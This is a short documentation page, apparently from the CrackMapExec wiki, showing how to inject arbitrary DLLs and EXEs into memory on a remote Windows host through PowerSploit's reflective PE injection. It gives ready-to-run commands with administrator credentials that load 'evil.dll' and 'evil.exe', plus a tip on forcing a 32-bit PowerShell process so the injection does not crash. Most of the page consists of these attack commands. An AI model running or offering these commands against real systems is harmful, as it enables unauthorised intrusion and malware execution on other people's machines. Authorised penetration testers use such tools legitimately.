#EXE/DLL Injection
CrackMapExec automates injecting PEs and DLLs in memory using PowerSploit's ```Invoke-ReflectivePEInjection``` script, in the following example we're injecting a DLL ```evil.dll```:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject dll --path ~/evil.dll
```

and an EXE ```evil.exe```:
```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject exe --path ~/evil.exe
```

#Dealing with System Architectures (Important! Please read!)
CrackMapExec (or the underlying PowerSploit script for that matter) has no way of detecting if the architecture of the PowerShell process and the EXE/DLL you're injecting match.
By default, on a 64-bit Windows system a 64-bit PowerShell process is created which will crash if you inject a 32-bit EXE/DLL and vice-versa. Unless you're injecting a 64-bit EXE/DLL, you should always use the ```--force-ps32``` flag when targeting a 64-bit OS to create a 32-bit PowerShell process.

Example:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --force-ps32 --inject dll --path ~/evil.dll
```